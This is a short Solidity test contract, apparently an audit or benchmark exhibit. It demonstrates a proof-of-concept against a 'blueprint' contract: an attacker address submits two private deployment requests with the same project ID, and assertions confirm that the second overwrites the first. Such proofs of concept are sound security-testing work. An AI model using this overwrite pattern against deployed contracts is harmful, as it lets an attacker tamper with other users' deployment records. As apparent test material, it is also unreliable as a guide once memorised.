// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_205_L06_r3 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xB0B);
        _attacker(attacker);

        bytes32 pid = keccak256("same-project-different-proposal");
        string memory prop1 = "base64-proposal-one";
        string memory prop2 = "base64-proposal-two";
        string memory url1 = "https://server-one.example";
        string memory url2 = "https://server-two.example";

        vm.startPrank(attacker);
        bytes32 req1 = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, prop1, address(0), url1
        );

        (bool ok2, bytes memory ret) = address(blueprint).call(
            abi.encodeWithSelector(
                blueprint.createProjectIDAndPrivateDeploymentRequest.selector,
                pid,
                prop2,
                address(0),
                url2
            )
        );
        vm.stopPrank();

        assertTrue(ok2, "second request with same projectId should succeed to overwrite");
        bytes32 req2 = abi.decode(ret, (bytes32));
        assertTrue(req1 != req2, "request ids should differ");
        assertEq(
            blueprint.getLatestDeploymentRequestID(attacker),
            req2,
            "latest deployment request should be overwritten"
        );
    }
}
